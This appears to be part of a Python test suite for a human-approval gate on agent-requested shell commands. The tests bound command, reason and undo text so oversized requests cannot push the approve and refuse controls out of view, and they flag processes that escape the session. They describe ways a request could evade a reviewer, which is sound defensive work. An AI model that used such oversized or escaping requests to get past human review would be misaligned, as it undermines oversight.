    The hazard: 165 commands joined by ``&&`` on one line are nine rows of
    block and 165 rows of breakdown, with the presses under all of them.
    """
    chained = " && ".join(["a"] * 165)
    assert len(chained) <= c.MAX_COMMAND_CHARS
    assert command_refusal(chained) is RequestRefusal.TOO_MANY_SEGMENTS

    for joiner in (" && ", " || ", "; ", " | "):
        at = joiner.join(["true"] * c.MAX_COMMAND_SEGMENTS)
        assert command_refusal(at) is None, joiner
        assert command_refusal(at + joiner + "true") is RequestRefusal.TOO_MANY_SEGMENTS, joiner
    # Counted as the row's breakdown counts them, so an operator inside quotes
    # is a character of an argument and not a cut.
    quoted = "grep -E '" + "|".join(["x"] * 40) + "' f"
    assert command_refusal(quoted) is None
    assert len(commandtext.breakdown(quoted).segments) == 1
    assert len(commandtext.breakdown(chained).segments) == 165
    assert str(c.MAX_COMMAND_SEGMENTS) in RequestRefusal.TOO_MANY_SEGMENTS.sentence


def _worst_blocks() -> list[str]:
    """
    Commands made to be tall, each as large as it may be and still be accepted.
    """
    shown, chars = c.MAX_COMMAND_SHOWN_CHARS, c.MAX_COMMAND_CHARS
    per_line = chars // c.MAX_COMMAND_LINES
    # A cut is not made beside a space where it can be made elsewhere, so
    # pairs of letters among single ones are what would pull a cut leftwards.
    pulled = ("ab" + " x" * 47) * 30
    spaced = ("x" + " " * c.MAX_COMMAND_SPACE_RUN) * 200
    return [
        "x" * chars,
        "\u4e2d" * (shown // 8),
        "\U0010ffff" * (shown // 10),
        pulled[:chars].rstrip(),
        spaced[: chars - 1] + "x",
        "\n".join(["x" * (per_line - 3)] * c.MAX_COMMAND_LINES),
        "\n".join([pulled[: per_line - 3].rstrip()] * c.MAX_COMMAND_LINES),
        "\n".join(["\u4e2d" * ((per_line - 3) // 8)] * c.MAX_COMMAND_LINES),
    ]


def test_the_block_of_the_largest_command_there_can_be_is_forty_rows_at_a_hundred_columns() -> None:
    """
    The bounds together: nothing ``command_refusal`` accepts draws a block
    taller than this, whatever it is made of. Not rendered -- counted off the
    rows ``command_view`` would draw.
    """
    for text in _worst_blocks():
        assert command_refusal(text) is None, text[:40]
        rows = _block_rows(text)
        assert len(rows) <= _BLOCK_ROWS, (text[:40], len(rows))
        assert all(row.strip() for row in rows), text[:40]
    # By arithmetic as well as by example: every row but the last of a line is
    # at least three quarters of the block wide.
    least = _BLOCK_COLUMNS - _BLOCK_COLUMNS // 4
    assert -(-c.MAX_COMMAND_SHOWN_CHARS // least) + c.MAX_COMMAND_LINES <= _BLOCK_ROWS


def test_what_the_new_bounds_refuse_was_tall_before_them() -> None:
    """
    The three commands of the finding, measured: each is over the forty rows somewhere.
    """
    assert len(_block_rows("echo " + "\u4e2d" * 1_900)) > 150
    blank = [row for row in _block_rows("echo a" + " " * 1_900 + "b") if not row.strip()]
    assert len(blank) >= 19


def test_the_reason_and_the_expectation_are_bounded_in_lines_too() -> None:
    """
    The hazard: a reason of a thousand newlines is under the character bound
    and puts the presses a thousand rows below the command.
    """
    tall = "\n" * 999
    assert len(tall) <= c.MAX_REASON_CHARS
    assert request_refusal("make", tall, "what") is RequestRefusal.REASON_TOO_MANY_LINES
    assert request_refusal("make", "why", tall) is RequestRefusal.EXPECTS_TOO_MANY_LINES

    reason = "\n".join(["r"] * c.MAX_REASON_LINES)
    expects = "\n".join(["e"] * c.MAX_EXPECTS_LINES)
    assert request_refusal("make", reason, expects) is None
    assert request_refusal("make", reason + "\nr", expects) is (
        RequestRefusal.REASON_TOO_MANY_LINES
    )
    assert request_refusal("make", reason, expects + "\ne") is (
        RequestRefusal.EXPECTS_TOO_MANY_LINES
    )
    # Every break a text can be drawn with is a line: not only the newline.
    for breaker in ("\r", "\r\n", "\x0b", "\x0c", "\x1c", "\x85", "\u2028", "\u2029"):
        assert request_refusal("make", breaker.join(["r"] * 20), "what") is (
            RequestRefusal.REASON_TOO_MANY_LINES
        ), repr(breaker)
        assert request_refusal("make", "why", breaker.join(["e"] * 20)) is (
            RequestRefusal.EXPECTS_TOO_MANY_LINES
        ), repr(breaker)
    # The command's own refusal comes first, and the length before the lines.
    assert request_refusal("-x", tall, tall) is RequestRefusal.LEADS_WITH_OPTION
    assert request_refusal("make", "r\n" * 600, "what") is RequestRefusal.REASON_TOO_LONG
    assert str(c.MAX_REASON_LINES) in RequestRefusal.REASON_TOO_MANY_LINES.sentence
    assert str(c.MAX_EXPECTS_LINES) in RequestRefusal.EXPECTS_TOO_MANY_LINES.sentence


@pytest.mark.parametrize(
    ("reason", "expects", "expected"),
    [
        ("a\x00b", "fine", RequestRefusal.REASON_NUL),
        ("a\ud800b", "fine", RequestRefusal.REASON_LONE_SURROGATE),
        ("a\udfff", "fine", RequestRefusal.REASON_LONE_SURROGATE),
        ("fine", "\x00", RequestRefusal.EXPECTS_NUL),
        ("fine", "x\udc00", RequestRefusal.EXPECTS_LONE_SURROGATE),
        # The reason is judged first, and a NUL ahead of a surrogate.
        ("\ud800\x00", "\x00", RequestRefusal.REASON_NUL),
        ("\ud800", "\x00", RequestRefusal.REASON_LONE_SURROGATE),
        # Either side of the surrogate block, and a whole pair, are characters.
        ("\ud7ff \ue000 \U0001f600", "\U0010ffff", None),
    ],
)
def test_a_reason_or_an_expectation_that_cannot_be_encoded_is_refused(
    reason: str, expects: str, expected: RequestRefusal | None
) -> None:
    """
    Neither can be drawn by the binding or written to the record's file, so a
    request holding one would be a row nobody could read or refuse.
    """
    assert request_refusal("make", reason, expects) is expected
    # The command's own refusal still comes first.
    assert request_refusal("", reason, expects) is RequestRefusal.EMPTY
    if expected is None:
        (reason + expects).encode("utf-8")


# -- a command's tag, and what is known by it --------------------------------------


_DIGEST = "0f" * 32


@pytest.mark.parametrize(
    "tag",
    [
        "",
        "PPTMSTR_COMMAND=cmd-20261013T101500Z-0123456789ab",
        "0f" * 31,
        "0f" * 33,
        "0F" * 32,
        "0g" * 32,
        "0f" * 31 + "0\n",
    ],
)
def test_a_tag_on_a_record_is_a_digest_and_nothing_else(tag: str) -> None:
    """
    The record is a file a contained session may read. What it holds is
    compared with a digest of what a process carries; a field that would take
    the value itself, or the entry a build before this one wrote, would be
    the way the value came to be on disk.
    """
    assert not c.is_tag_digest(tag)
    with pytest.raises(ValueError, match="tag"):
        c.Started(pid=9, pgid=9, at=1.0, tag=tag)


def test_a_started_record_may_have_no_tag_or_a_digest_and_no_group_or_one() -> None:
    assert c.Started(pid=9, pgid=9, at=1.0).tag is None
    assert c.is_tag_digest(_DIGEST) and not c.is_tag_digest(None) and not c.is_tag_digest(7)
    held = c.Started(pid=9, pgid=9, at=1.0, tag=_DIGEST, cgroup="0::/a")
    assert (held.tag, held.cgroup) == (_DIGEST, "0::/a")
    for wrong in ("", "x" * (c.MAX_CGROUP_CHARS + 1)):
        with pytest.raises(ValueError, match="cgroup"):
            c.Started(pid=9, pgid=9, at=1.0, cgroup=wrong)


def test_an_end_says_what_could_not_be_read_beside_it_and_names_at_most_four() -> None:
    end = c.End(c.Exited(0), at=1.0, escaped=(), unreadable=(70, 71, 72, 73, 74))
    assert end.remarks == (
        "5 processes started during it, beside it and outside its shell's session, could not"
        " be read for its PPTMSTR_COMMAND and may be its: pid 70, 71, 72, 73 and 1 more, as"
        " of its end. To look: ps -o pid,pgid,sid,lstart,args -p 70,71,72,73",
    )
    one = c.End(c.Exited(0), at=1.0, unreadable=(70,)).remarks
    assert one[0].startswith("1 process started during it,") and "pid 70, as of" in one[0]
    assert c.End(c.Exited(0), at=1.0).remarks == ()
    for outcome, pids in ((c.Refused("no"), (70,)), (c.Exited(0), (1,))):
        with pytest.raises(ValueError, match="unreadable"):
            c.End(outcome, at=1.0, unreadable=pids)


def test_a_survivor_with_no_shell_is_only_what_carried_its_tag() -> None:
    """
    With the shell gone its pid is anybody's. A record that fell back on the
    shell's own group for its kill line would name whoever has it now.
    """
    found = c.Survivor(
        pid=50, pgid=50, members=2, pids=(51,), groups=(58,), marked=(51, 58), shell=False
    )
    assert found.alive == 2
    outside = c.Survivor(pid=50, pgid=50, members=0, groups=(70,), escaped=(70,), shell=False)
    assert outside.alive == 1
    assert c.Survivor(pid=50, pgid=50, members=2, groups=(50,), escaped=(70, 71)).alive == 4
    for wrong in (
        # Nothing to aim at.
        {"members": 1, "marked": (51,), "shell": False},
        # Counted, and not listed.
        {"members": 2, "marked": (51,), "pids": (51,), "shell": False},
        # Nothing alive at all, in the session or out.
        {"members": 0, "shell": False, "groups": (70,)},
        {"members": 0},
        # What only a look by tag finds, on a record of a session.
        {"members": 1, "marked": (51,)},
        {"members": 1, "unread": 1},
        {"members": 1, "unread": -1, "shell": False, "marked": (51,), "pids": (51,)},
        # Numbers that are not a process's or a group's own.
        {"members": 1, "pids": (1,)},
        {"members": 1, "escaped": (0,)},
        {"members": 1, "marked": (1,), "pids": (51,), "shell": False},
    ):
        with pytest.raises(ValueError):
            c.Survivor(pid=50, pgid=50, **wrong)  # type: ignore[arg-type]


def test_what_left_the_session_is_said_with_a_line_that_looks_and_none_that_kills() -> None:
    assert End(c.Exited(0), at=1.0).escaped is None
    assert End(c.Exited(0), at=1.0, escaped=()).remarks == ()
    assert End(c.Exited(0), at=1.0, escaped=()).escaped_remark is None
    (one,) = End(c.TimedOut(), at=1.0, escaped=(4301,)).remarks
    assert one == (
        "1 process it started is ALIVE outside its shell's session, and pptmstr did not end"
        " it: pid 4301, as of its end. To look: ps -o pid,pgid,sid,lstart,args -p 4301"
    )
    end = End(c.Exited(0), at=1.0, leftover=2, unconfirmed="why", escaped=(7, 8, 9, 10, 11))
    assert [remark.split()[0] for remark in end.remarks] == ["2", "5", "NOT"]
    assert "5 processes it started are ALIVE" in end.remarks[1]
    assert "did not end them: pid 7, 8, 9, 10 and 1 more, as of" in end.remarks[1]
    assert end.remarks[1].endswith("-p 7,8,9,10") and "kill" not in end.remarks[1]
    assert c.ps_line((7, 8)) == "ps -o pid,pgid,sid,lstart,args -p 7,8"
    for outcome in (c.NotStarted("x"), c.Refused("x"), c.Withdrawn(), c.Lapsed()):
        with pytest.raises(ValueError, match="escaped"):
            End(outcome, at=1.0, escaped=())
    for pid in (0, 1):
        with pytest.raises(ValueError, match="escaped"):
            End(c.Exited(0), at=1.0, escaped=(pid,))


# -- what a step owes the commands' files -----------------------------------------
#
# ``owed_records`` is typed on two maps so these can build what today's reducer
# never produces: an end replaced on a command that never ran, and a command that
# appears already closed outside a restore. Each is a guard of the derivation, and
# only here can it be reached.

_OTHER_ID = "cmd-20261013T101500Z-0123456789ac"


def _ended_unrun(outcome: Any = None) -> Command:
    return _command(end=End(Refused("no") if outcome is None else outcome, at=4.0))


def test_the_same_map_owes_nothing() -> None:
    held = {_command().id: _command()}
    assert c.owed_records(held, held, restoring=False) == ()
    assert c.owed_records(held, held, restoring=True) == ()


def test_an_asked_command_that_appears_owes_its_request() -> None:
    asked = _command()
    assert c.owed_records({}, {asked.id: asked}, restoring=False) == (c.RequestOwed(asked),)


@pytest.mark.parametrize(
    "appeared",
    [_command(run=_run()), _ended_unrun(), _command(run=_run(), end=End(Exited(0), at=4.0))],
    ids=["running", "ended-unrun", "ended-after-a-run"],
)
def test_a_command_that_appears_not_asked_outside_a_restore_owes_nothing(
    appeared: Command,
) -> None:
    assert c.owed_records({}, {appeared.id: appeared}, restoring=False) == ()


@pytest.mark.parametrize(
    "appeared",
    [_command(), _command(run=_run()), _ended_unrun(), _ended_unrun(Withdrawn())],
    ids=["asked", "running", "refused", "withdrawn"],
)
def test_a_command_that_appears_in_a_restore_is_from_a_file_and_never_owes_a_record(
    appeared: Command,
) -> None:
    assert c.owed_records({}, {appeared.id: appeared}, restoring=True) == (c.FromFile(appeared.id),)


@pytest.mark.parametrize("outcome", [Refused("no"), Withdrawn(), Lapsed()])
def test_an_end_gained_with_no_run_owes_its_end(outcome: Any) -> None:
    asked, ended = _command(), _ended_unrun(outcome)
    assert c.owed_records({asked.id: asked}, {ended.id: ended}, restoring=False) == (
        c.EndOwed(ended),
    )


def test_an_end_gained_after_a_run_owes_nothing_here() -> None:
    # The runner writes that end, beside the run it closes.
    running = _command(run=_run())
    over = dataclasses.replace(running, end=End(Exited(0), at=4.0))
    assert c.owed_records({running.id: running}, {over.id: over}, restoring=False) == ()


def test_an_end_replaced_on_a_command_that_never_ran_owes_nothing() -> None:
    refused, withdrawn = _ended_unrun(), _ended_unrun(Withdrawn())
    assert c.owed_records({refused.id: refused}, {withdrawn.id: withdrawn}, restoring=False) == ()


def test_a_change_that_is_not_an_end_owes_nothing() -> None:
    asked = _command()
    for changed in (
        _command(run=_run()),
        _command(run=_run(), stop_asked_at=3.0),
        dataclasses.replace(_ended_unrun(), first_delivered_at=5.0),
    ):
        was = asked if changed.run is not None else _ended_unrun()
        assert c.owed_records({was.id: was}, {changed.id: changed}, restoring=False) == ()


def test_a_command_gone_from_the_map_owes_nothing() -> None:
    asked = _command()
    assert c.owed_records({asked.id: asked}, {}, restoring=False) == ()


def test_what_is_owed_comes_in_the_order_the_map_after_holds() -> None:
    first, second = _command(id=_OTHER_ID), _command()
    after = {first.id: first, second.id: second}
    assert c.owed_records({}, after, restoring=False) == (
        c.RequestOwed(first),
        c.RequestOwed(second),
    )
    assert c.owed_records({}, after, restoring=True) == (
        c.FromFile(first.id),
        c.FromFile(second.id),
    )
    # A refusal and an appearance in one step, each where ``after`` holds it.
    refused = _ended_unrun()
    assert c.owed_records(
        {second.id: second}, {first.id: first, refused.id: refused}, restoring=False
    ) == (c.RequestOwed(first), c.EndOwed(refused))


# -- what a command writes, and how to undo it ------------------------------------


def _target(environment: str = "staging", target: str = "users table") -> c.WriteTarget:
    return c.WriteTarget(environment=environment, target=target)


def test_a_request_that_does_not_say_what_it_writes_is_not_stated_and_not_nothing() -> None:
    """
    ``writes`` None is a request filed before the field, and the default, so a
    record built without it can only read as not stated. ``NOTHING`` is a value
    of its own and never equal to None or to an empty list of targets; an empty
    list is refused, since it would be neither.
    """
    legacy = Command(id="x", asker=("s", None), asked=ASKED, reason="r", expects="e", asked_at=0.0)
    assert legacy.writes is None and legacy.undo is None
    assert c.NOTHING is not None and c.NOTHING != typing.cast(object, ())
    assert "nothing" not in c.WRITES_NOT_STATED.split(": ", 1)[1].split()
    with pytest.raises(ValueError):
        dataclasses.replace(legacy, writes=())
    # Not refused by the record's own rule: only the bus refuses an agent that leaves it out.
    assert c.request_refusal(ASKED, "r", "e") is None
    assert c.request_refusal(ASKED, "r", "e", None, None) is None


def test_an_unreadable_key_is_marked_with_nothing_beside_it() -> None:
    """
    ``unreadable`` names an optional key its file held unreadable; the key's own
    field is None beside it, and only ``OPTIONAL_KEYS`` may be named, once each.
    """
    base = Command(id="x", asker=("s", None), asked=ASKED, reason="r", expects="e", asked_at=0.0)
    marked = dataclasses.replace(base, unreadable=(("writes", "request.json: 'writes' is 3"),))
    assert marked.unreadable_reason("writes") == "request.json: 'writes' is 3"
    assert marked.unreadable_reason("undo") is None and base.unreadable_reason("writes") is None
    assert c.UNREADABLE_IN_FILE not in c.WRITES_NOT_STATED and "nothing" not in c.UNREADABLE_IN_FILE
    for bad in (
        {"unreadable": (("asked", "why"),)},
        {"unreadable": (("writes", "a"), ("writes", "b"))},
        {"unreadable": (("writes", "why"),), "writes": c.NOTHING},
        {"unreadable": (("undo", "why"),), "undo": "restore"},
    ):
        with pytest.raises(ValueError):
            dataclasses.replace(base, **bad)  # type: ignore[arg-type]


@pytest.mark.parametrize(
    ("writes", "undo", "refusal"),
    [
        (c.NOTHING, None, None),
        (c.NOTHING, "nothing to undo", None),
        ((_target(),), "restore the dump at /backups/x.sql; needs db admin", None),
        ((_target(),) * c.MAX_WRITES, "none: the mail is sent", None),
        ((_target(),), "  NONE: deletes are final", None),
        ((), "x", RequestRefusal.WRITES_EMPTY),
        ((_target(),) * (c.MAX_WRITES + 1), "x", RequestRefusal.WRITES_TOO_MANY),
        ((_target(" "),), "x", RequestRefusal.WRITE_BLANK),
        ((_target(target=""),), "x", RequestRefusal.WRITE_BLANK),
        ((_target("e" * (c.MAX_WRITE_ENVIRONMENT_CHARS + 1)),), "x", RequestRefusal.WRITE_TOO_LONG),
        (
            (_target(target="t" * (c.MAX_WRITE_TARGET_CHARS + 1)),),
            "x",
            RequestRefusal.WRITE_TOO_LONG,
        ),
        (
            (_target("e" * c.MAX_WRITE_ENVIRONMENT_CHARS, "t" * c.MAX_WRITE_TARGET_CHARS),),
            "x",
            None,
        ),
        ((_target(target="a\nb"),), "x", RequestRefusal.WRITE_MULTILINE),
        ((_target(target="a\x00"),), "x", RequestRefusal.WRITE_NUL),
        ((_target("\udc80"),), "x", RequestRefusal.WRITE_LONE_SURROGATE),
        ((_target(),), None, RequestRefusal.UNDO_MISSING),
        ((_target(),), " \n", RequestRefusal.UNDO_MISSING),
        ((_target(),), "none:", RequestRefusal.UNDO_NONE_WITHOUT_WHY),
        ((_target(),), "None:   ", RequestRefusal.UNDO_NONE_WITHOUT_WHY),
        ((_target(),), "u" * (c.MAX_UNDO_CHARS + 1), RequestRefusal.UNDO_TOO_LONG),
        ((_target(),), "u\n" * (c.MAX_UNDO_LINES + 1), RequestRefusal.UNDO_TOO_MANY_LINES),
        ((_target(),), "u\x00", RequestRefusal.UNDO_NUL),
        ((_target(),), "u\ud800", RequestRefusal.UNDO_LONE_SURROGATE),
        # An undo is held to its bounds whatever writes says, and when it says nothing.
        (None, "u\x00", RequestRefusal.UNDO_NUL),
        (c.NOTHING, "u" * (c.MAX_UNDO_CHARS + 1), RequestRefusal.UNDO_TOO_LONG),
    ],
)
def test_writes_and_undo_are_held_to_the_rules_expects_is(
    writes: c.Writes | None, undo: str | None, refusal: RequestRefusal | None
) -> None:
    assert c.request_refusal(ASKED, "r", "e", writes, undo) is refusal
    if refusal is not None:
        assert refusal.sentence.strip()


def test_the_command_is_refused_first_whatever_writes_says() -> None:
    assert c.request_refusal("", "r", "e", (), None) is RequestRefusal.EMPTY


def test_none_with_a_reason_is_the_one_undo_drawn_as_cannot_be_undone() -> None:
    assert c.undo_impossible("none: the email is sent")
    assert c.undo_impossible("  None: x")
    assert not c.undo_impossible("git revert HEAD; none: needed")
    assert not c.undo_impossible("nonetheless, revert it")


@pytest.mark.parametrize(
    ("finding", "refusal"),
    [
        ("it runs the Makefile", None),
        ("x" * c.MAX_REVIEW_CHARS, None),
        ("", RequestRefusal.REVIEW_EMPTY),
        (" \n\t", RequestRefusal.REVIEW_EMPTY),
        ("x" * (c.MAX_REVIEW_CHARS + 1), RequestRefusal.REVIEW_TOO_LONG),
        ("a\n" * (c.MAX_REVIEW_LINES + 1), RequestRefusal.REVIEW_TOO_MANY_LINES),
        ("a\x00", RequestRefusal.REVIEW_NUL),
        ("a\udfff", RequestRefusal.REVIEW_LONE_SURROGATE),
    ],
)
def test_a_reviews_finding_is_held_to_a_reasons_rules_and_is_not_empty(
    finding: str, refusal: RequestRefusal | None
) -> None:
    assert c.review_refusal(finding) is refusal
